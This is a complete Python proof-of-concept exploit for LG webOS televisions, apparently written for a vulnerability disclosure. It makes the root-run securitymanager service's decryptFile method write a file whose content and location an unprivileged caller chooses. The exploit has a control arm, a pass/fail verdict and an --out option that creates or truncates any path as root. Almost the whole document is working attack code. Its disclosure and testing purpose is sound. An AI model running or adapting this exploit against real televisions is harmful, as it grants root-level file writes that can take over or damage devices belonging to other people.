#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""An unprivileged process makes securitymanager write a file of its choosing as root.

Run this ON the television as any non-root user, with the platform's own
Python interpreter by its exact path (the hub takes the caller's role from
/proc/<pid>/exe):

    /usr/bin/python3.12 decryptfile_root_write.py   # webOS 11.2.0
    /usr/bin/python3.10 decryptfile_root_write.py   # webOS 10.x
    /usr/bin/python3.8  decryptfile_root_write.py   # webOS 8.3.x
    /usr/bin/python2.7  decryptfile_root_write.py   # webOS 5.6.2 and 6.5.3

It uses only the standard library (ctypes) and the platform's own
libluna-service2 and GLib. Nothing is installed and no key material of the
device is used.

luna://com.webos.service.sm/crypto/decryptFile takes a ciphertext path, an
AES-256-CBC key ("encKey") and IV ("IV") from the caller, decrypts the file
and copies the plaintext to "decryptedFilePath" with fopen(path, "w").
Nothing checks that output path. securitymanager runs as root, so the caller
chooses the content and the location of a root-owned file. The method is
granted to the luna group "all" ("*/*"). That group is held by
com.webos.rm.client.* (and, on 5.6.2 and 6.5.3, com.webos.media.client.*),
and the shipped role of each interpreter above lets it register such a name.

The script:
  1. creates a private directory /tmp/poc0062-<hex> owned by the caller;
  2. encrypts a plaintext of its own with a key and IV of its own
     (AES-256-CBC, PKCS#7), and writes the ciphertext there;
  3. arm C (control): registers com.example.nogrant.<hex>, which no
     client-permission file grants, and sends the request. The hub must
     answer "Denied method call" and no output file may appear;
  4. arm B: registers com.webos.rm.client.<hex> (com.webos.media.client.<hex>
     under python2.7) and sends the same request with "removeEncryptedFile": 2,
     so the input is kept. The output file must appear, owned by uid 0, and
     hold the plaintext;
  5. removes everything it created (the directory is the caller's and is not
     sticky, so the caller can unlink the root-owned output).

--out PATH sends arm B's output to PATH instead, to show that the location is
the caller's choice. PATH is created or truncated as root and is not removed.

Exit status: 0 PASS, 1 FAIL, 2 inconclusive or a precondition is not met.

As root, --verify runs steps 1-5 in a child that first drops to --uid/--gid
(default 505), then reads the output file and the securitymanager unit state
as root. Root does not send any request. Run this only on a television you
own or may test.
"""

from __future__ import print_function

import binascii
import ctypes
import json
import optparse
import os
import subprocess
import sys

try:
    from hashlib import sha256
except ImportError:         # some platform python2.7 builds cannot import hashlib
    def sha256(data):
        """FIPS 180-4 SHA-256 in pure Python; returns an object with hexdigest()."""
        k = [int(x, 16) for x in (
            "428a2f98 71374491 b5c0fbcf e9b5dba5 3956c25b 59f111f1 923f82a4 ab1c5ed5 "
            "d807aa98 12835b01 243185be 550c7dc3 72be5d74 80deb1fe 9bdc06a7 c19bf174 "
            "e49b69c1 efbe4786 0fc19dc6 240ca1cc 2de92c6f 4a7484aa 5cb0a9dc 76f988da "
            "983e5152 a831c66d b00327c8 bf597fc7 c6e00bf3 d5a79147 06ca6351 14292967 "
            "27b70a85 2e1b2138 4d2c6dfc 53380d13 650a7354 766a0abb 81c2c92e 92722c85 "
            "a2bfe8a1 a81a664b c24b8b70 c76c51a3 d192e819 d6990624 f40e3585 106aa070 "
            "19a4c116 1e376c08 2748774c 34b0bcb5 391c0cb3 4ed8aa4a 5b9cca4f 682e6ff3 "
            "748f82ee 78a5636f 84c87814 8cc70208 90befffa a4506ceb bef9a3f7 c67178f2").split()]
        h = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
             0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19]
        m = bytearray(data)
        n = len(m) * 8
        m += bytearray([0x80]) + bytearray((55 - len(m)) % 64) + bytearray(
            (n >> s) & 0xff for s in range(56, -8, -8))

        def r(x, s):
            return ((x >> s) | (x << (32 - s))) & 0xffffffff
        for i in range(0, len(m), 64):
            w = [int(binascii.hexlify(bytes(m[i + j:i + j + 4])), 16) for j in range(0, 64, 4)]
            for j in range(16, 64):
                s0 = r(w[j - 15], 7) ^ r(w[j - 15], 18) ^ (w[j - 15] >> 3)
                s1 = r(w[j - 2], 17) ^ r(w[j - 2], 19) ^ (w[j - 2] >> 10)
                w.append((w[j - 16] + s0 + w[j - 7] + s1) & 0xffffffff)
            a, b, c, d, e, f, g, hh = h
            for j in range(64):
                t1 = (hh + (r(e, 6) ^ r(e, 11) ^ r(e, 25)) + ((e & f) ^ (~e & g)) + k[j] + w[j]) \
                    & 0xffffffff
                t2 = ((r(a, 2) ^ r(a, 13) ^ r(a, 22)) + ((a & b) ^ (a & c) ^ (b & c))) & 0xffffffff
                a, b, c, d, e, f, g, hh = (t1 + t2) & 0xffffffff, a, b, c, (d + t1) & 0xffffffff, e, f, g
            h = [(x + y) & 0xffffffff for x, y in zip(h, [a, b, c, d, e, f, g, hh])]
        digest = "".join("%08x" % x for x in h)

        class _D(object):
            def hexdigest(self):
                return digest
        return _D()

LIBLS = "/usr/lib/libluna-service2.so.3"
LIBGLIB = "/usr/lib/libglib-2.0.so.0"
URI = "luna://com.webos.service.sm/crypto/decryptFile"
HUB_DENIAL = "Denied method call"
# interpreter -> prefix of a name that its role allows and that holds "all"
INTERPS = {
    "/usr/bin/python3.12": "com.webos.rm.client.",
    "/usr/bin/python3.10": "com.webos.rm.client.",
    "/usr/bin/python3.8": "com.webos.rm.client.",
    "/usr/bin/python2.7": "com.webos.media.client.",
}
CONTROL_PREFIX = "com.example.nogrant."

# ---------------------------------------------------------------------------
# AES-256-CBC encryption (FIPS-197), pure Python, for the script's own input.
# ---------------------------------------------------------------------------


def _xt(a):
    a <<= 1
    return (a ^ 0x11b) & 0xff if a & 0x100 else a


def _sbox():
    exp, log = [0] * 256, [0] * 256
    x = 1
    for i in range(255):
        exp[i] = x
        log[x] = i
        x ^= _xt(x)
    box = []
    for i in range(256):
        inv = exp[(255 - log[i]) % 255] if i else 0
        s = inv
        for k in range(1, 5):
            s ^= ((inv << k) | (inv >> (8 - k))) & 0xff
        box.append(s ^ 0x63)
    return box


SBOX = _sbox()


def _expand(key):
    words = [list(key[i:i + 4]) for i in range(0, 32, 4)]
    rcon = 1
    for i in range(8, 60):
        t = list(words[i - 1])
        if i % 8 == 0:
            t = [SBOX[b] for b in t[1:] + t[:1]]
            t[0] ^= rcon
            rcon = _xt(rcon)
        elif i % 8 == 4:
            t = [SBOX[b] for b in t]
        words.append([a ^ b for a, b in zip(words[i - 8], t)])
    return [sum(words[r * 4:r * 4 + 4], []) for r in range(15)]


def _block(rk, s):
    s = [a ^ b for a, b in zip(s, rk[0])]
    for r in range(1, 15):
        s = [SBOX[b] for b in s]
        s = [s[(i + 4 * (i % 4)) % 16] for i in range(16)]       # ShiftRows
        if r != 14:
            m = []
            for c in range(4):
                a = s[4 * c:4 * c + 4]
                t = a[0] ^ a[1] ^ a[2] ^ a[3]
                m += [a[i] ^ t ^ _xt(a[i] ^ a[(i + 1) % 4]) for i in range(4)]
            s = m
        s = [a ^ b for a, b in zip(s, rk[r])]
    return s


def aes256_cbc_encrypt(key, iv, data):
    rk = _expand(bytearray(key))
    pad = 16 - len(data) % 16
    data = bytearray(data) + bytearray([pad] * pad)
    prev, out = list(bytearray(iv)), bytearray()
    for i in range(0, len(data), 16):
        prev = _block(rk, [a ^ b for a, b in zip(data[i:i + 16], prev)])
        out += bytearray(prev)
    return bytes(out)


def selftest():
    """FIPS-197 appendix C.3, and one CBC vector that `openssl enc -aes-256-cbc` made."""
    k = bytes(bytearray(range(32)))
    pt = binascii.unhexlify("00112233445566778899aabbccddeeff")
    got = binascii.hexlify(bytes(bytearray(_block(_expand(bytearray(k)), list(bytearray(pt))))))
    ok1 = got == b"8ea2b7ca516745bfeafc49904b496089"
    ct = aes256_cbc_encrypt(b"poc0062decryptfilekey0123456789a", b"poc0062decryptiv",
                            b"poc0062 decryptFile test text..\n")
    ok2 = binascii.hexlify(ct)[:16] == b"f44dcd8e569bd9f5"
    return ok1 and ok2

# ---------------------------------------------------------------------------
# luna-service2 client
# ---------------------------------------------------------------------------


def luna_call(name, uri, payload, timeout=10):
    """Register as NAME, send one call, return (registered, reply text or None)."""
    ls = ctypes.CDLL(LIBLS)
    g = ctypes.CDLL(LIBGLIB)

    class LSError(ctypes.Structure):
        _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                    ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                    ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                    ("magic", ctypes.c_ulong)]

    err = LSError()
    ls.LSErrorInit(ctypes.byref(err))
    sh = ctypes.c_void_p()
    if not ls.LSRegister(name.encode(), ctypes.byref(sh), ctypes.byref(err)):
        return False, (err.message or b"").decode("utf-8", "replace")
    g.g_main_loop_new.restype = ctypes.c_void_p
    loop = ctypes.c_void_p(g.g_main_loop_new(None, 0))
    ls.LSGmainAttach(sh, loop, ctypes.byref(err))
    ls.LSMessageGetPayload.restype = ctypes.c_char_p
    reply = []
    cb_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    to_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)

    def on_reply(_h, msg, _c):
        reply.append((ls.LSMessageGetPayload(msg) or b"").decode("utf-8", "replace"))
        g.g_main_loop_quit(loop)
        return True

    def on_timeout(_d):
        g.g_main_loop_quit(loop)
        return 0

    cb, to = cb_t(on_reply), to_t(on_timeout)
    tok = ctypes.c_ulong(0)
    if not ls.LSCallOneReply(sh, uri.encode(), payload.encode(), cb, None,
                             ctypes.byref(tok), ctypes.byref(err)):
        return True, "CALL-FAILED: " + (err.message or b"").decode("utf-8", "replace")
    g.g_timeout_add_seconds(timeout, to, None)
    g.g_main_loop_run(loop)
    return True, (reply[0] if reply else None)


def cap_eff():
    """CapEff of this process, from /proc/self/status (0000000000000000 = no capabilities)."""
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except (IOError, OSError):
        pass
    return "unknown"


def token_hex(n):
    try:
        raw = os.urandom(n)
    except (NotImplementedError, OSError):     # no /dev/urandom: uniqueness is all we need
        import time
        seed = int(time.time() * 1e6) ^ (os.getpid() << 20)
        raw = bytearray((seed >> (8 * (i % 8)) ^ i * 151) & 0xff for i in range(n))
    return binascii.hexlify(bytes(raw)).decode()


def interp():
    exe = os.path.realpath(sys.executable)
    return exe if exe in INTERPS else None


def arm(name, payload):
    """One registration per process, so each arm has its own bus identity."""
    proc = subprocess.Popen([interp(), os.path.abspath(__file__), "--arm", name, payload],
                            stdout=subprocess.PIPE, universal_newlines=True)
    out = proc.communicate()[0].strip()
    try:
        return json.loads(out.splitlines()[-1])
    except (ValueError, IndexError):
        return {"registered": None, "reply": out[-300:]}


def describe(path, want=None):
    try:
        st = os.lstat(path)
    except OSError:
        return {"present": False}
    d = {"present": True, "uid": st.st_uid, "gid": st.st_gid,
         "mode": "%04o" % (st.st_mode & 0o7777), "size": st.st_size}
    try:
        with open(path, "rb") as fh:
            data = fh.read()
        d["sha256"] = sha256(data).hexdigest()
        if want is not None:
            d["is_plaintext"] = data == want
    except (IOError, OSError) as exc:
        d["read"] = str(exc)
    return d


def compact(text):
    return "".join((text or "").split())


def run_unprivileged(opts):
    tag = token_hex(3)
    key = token_hex(16).encode()        # 32 ASCII bytes: the AES-256 key
    iv = token_hex(8).encode()          # 16 ASCII bytes: the IV
    plain = ("LGTV-2026-0062 decryptFile wrote this file as root %s\n" % tag).encode()
    ct = aes256_cbc_encrypt(key, iv, plain)
    work = "/tmp/poc0062-" + tag
    os.mkdir(work, 0o755)
    os.chmod(work, 0o755)
    print("[=] caller uid=%d gid=%d CapEff=%s exe=%s" % (os.getuid(), os.getgid(), cap_eff(), interp()))
    print("[=] workdir %s, plaintext %d bytes, ciphertext %d bytes, key %s IV %s"
          % (work, len(plain), len(ct), key.decode(), iv.decode()))
    names = {"C": CONTROL_PREFIX + tag, "B": INTERPS[interp()] + tag}
    results = {}
    created = []
    try:
        for a in ("C", "B"):
            src = "%s/in-%s" % (work, a)
            dst = opts.out if (a == "B" and opts.out) else "%s/out-%s" % (work, a)
            fd = os.open(src, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
            os.write(fd, ct)
            os.close(fd)
            created.append(src)
            before = describe(dst)
            req = json.dumps({"encryptedFilePath": src, "decryptedFilePath": dst,
                              "encKey": key.decode(), "IV": iv.decode(),
                              "encSize": len(ct), "removeEncryptedFile": 2},
                             sort_keys=True, separators=(",", ":"))
            r = arm(names[a], req)
            after = describe(dst, plain)
            if after.get("present") and dst.startswith(work + "/"):
                created.append(dst)
            results[a] = {"name": names[a], "request": req, "registered": r.get("registered"),
                          "reply": r.get("reply"), "denied": HUB_DENIAL in (r.get("reply") or ""),
                          "caller_uid": r.get("uid"), "caller_capeff": r.get("capeff"),
                          "input": describe(src), "output_path": dst,
                          "output_before": before, "output": after}
            print("\nARM %s  name=%s  (%s)" % (a, names[a],
                  "control: no grant" if a == "C" else "holds group all"))
            print("  request    : %s" % req)
            print("  caller     : uid=%s euid=%s CapEff=%s" % (r.get("uid"), r.get("euid"), r.get("capeff")))
            print("  registered : %s" % r.get("registered"))
            print("  reply      : %s" % compact(r.get("reply")))
            print("  hub denied : %s" % results[a]["denied"])
            print("  input      : %s" % json.dumps(results[a]["input"], sort_keys=True))
            print("  output %s before: %s" % (dst, json.dumps(before, sort_keys=True)))
            print("  output %s after : %s" % (dst, json.dumps(after, sort_keys=True)))
    finally:
        if not opts.keep:
            for p in created + ["%s/tmp_in-C" % work, "%s/tmp_in-B" % work]:
                try:
                    os.unlink(p)
                except OSError:
                    pass
            try:
                os.rmdir(work)
            except OSError:
                pass
    c, b = results.get("C", {}), results.get("B", {})
    out = b.get("output", {})
    summary = {"uid": os.getuid(), "workdir": work, "control": c, "attack": b, "plain_len": len(plain)}
    if b.get("caller_uid") in (None, 0) or b.get("caller_capeff") != "0000000000000000":
        summary["verdict"] = "INCONCLUSIVE"
        print("\n[INCONCLUSIVE] the calling process was root or held capabilities (uid=%s CapEff=%s)"
              % (b.get("caller_uid"), b.get("caller_capeff")))
    elif not c.get("denied") or c.get("output", {}).get("present"):
        summary["verdict"] = "INCONCLUSIVE"
        print("\n[INCONCLUSIVE] the control name was not refused by the hub, or it left a file")
    elif b.get("output_before", {}).get("present") is False and out.get("present") \
            and out.get("uid") == 0 and out.get("is_plaintext"):
        summary["verdict"] = "PASS"
        print("\n[PASS] uid %d had securitymanager create %s as uid 0 (mode %s) holding the "
              "caller's plaintext; the ungranted control name was refused by the hub."
              % (os.getuid(), b["output_path"], out.get("mode")))
    else:
        summary["verdict"] = "FAIL"
        print("\n[FAIL] no root-owned output with the caller's plaintext")
    print("SUMMARY " + json.dumps(summary, sort_keys=True))
    return {"PASS": 0, "FAIL": 1}.get(summary["verdict"], 2)


def unit_state():
    try:
        out = subprocess.Popen(["systemctl", "show", "-p", "MainPID", "-p", "NRestarts",
                                "-p", "ActiveState", "securitymanager"],
                               stdout=subprocess.PIPE, universal_newlines=True).communicate()[0]
    except OSError as exc:
        return "systemctl: %s" % exc
    return " ".join(out.split())


def main():
    if len(sys.argv) == 4 and sys.argv[1] == "--arm":
        registered, reply = luna_call(sys.argv[2], URI, sys.argv[3])
        print(json.dumps({"registered": registered, "reply": reply, "uid": os.getuid(),
                          "euid": os.geteuid(), "capeff": cap_eff()}))
        return 0

    # optparse, not argparse: the python2.7 of webOS 5.x and 6.x ships no argparse
    ap = optparse.OptionParser(usage="%prog [options]", description=__doc__.split("\n\n")[0])
    ap.add_option("--out", metavar="PATH",
                  help="arm B output path (created or truncated as root; not removed)")
    ap.add_option("--keep", action="store_true", help="keep the work directory and its files")
    ap.add_option("--verify", action="store_true",
                  help="as root: run the arms as --uid/--gid, then read the results as root")
    ap.add_option("--uid", type="int", default=505, help="uid for --verify (default 505)")
    ap.add_option("--gid", type="int", default=505, help="gid for --verify (default 505)")
    ap.add_option("--selftest", action="store_true",
                  help="check the AES-256-CBC code against known vectors and exit")
    opts, _ = ap.parse_args()

    if opts.selftest:
        ok = selftest()
        print("AES-256-CBC self-test: %s" % ("ok" if ok else "FAILED"))
        return 0 if ok else 1
    if interp() is None:
        print("[-] run with %s by its exact path (now %s)"
              % (" or ".join(sorted(INTERPS)), sys.executable))
        return 2
    if not os.path.exists(LIBLS):
        print("[-] %s not found; run this on the television" % LIBLS)
        return 2
    if not selftest():
        print("[-] AES-256-CBC self-test failed")
        return 2

    if os.getuid() != 0:
        return run_unprivileged(opts)
    if not opts.verify:
        print("[-] running as root proves nothing; run as an unprivileged user, or as root "
              "with --verify to run the arms as --uid/--gid")
        return 2

    def drop():
        os.setgroups([])
        os.setgid(opts.gid)
        os.setuid(opts.uid)

    print("[verify] securitymanager before: %s" % unit_state())
    argv = [interp(), os.path.abspath(__file__), "--keep"] + (["--out", opts.out] if opts.out else [])
    proc = subprocess.Popen(argv, stdout=subprocess.PIPE, universal_newlines=True, preexec_fn=drop,
                            cwd="/tmp")
    text = proc.communicate()[0]
    sys.stdout.write(text)
    print("[verify] securitymanager after : %s" % unit_state())
    summary = {}
    for line in text.splitlines():
        if line.startswith("SUMMARY "):
            summary = json.loads(line[8:])
    if summary.get("uid") != opts.uid:
        print("[verify] the arms did not run as uid %d" % opts.uid)
        return 2
    path = summary["attack"]["output_path"]
    st = describe(path)
    print("[verify] as root: %s -> %s" % (path, json.dumps(st, sort_keys=True)))
    print("[verify] work directory kept for inspection: %s" % summary["workdir"])
    return {"PASS": 0, "FAIL": 1}.get(summary.get("verdict"), 2)


if __name__ == "__main__":
    sys.exit(main())
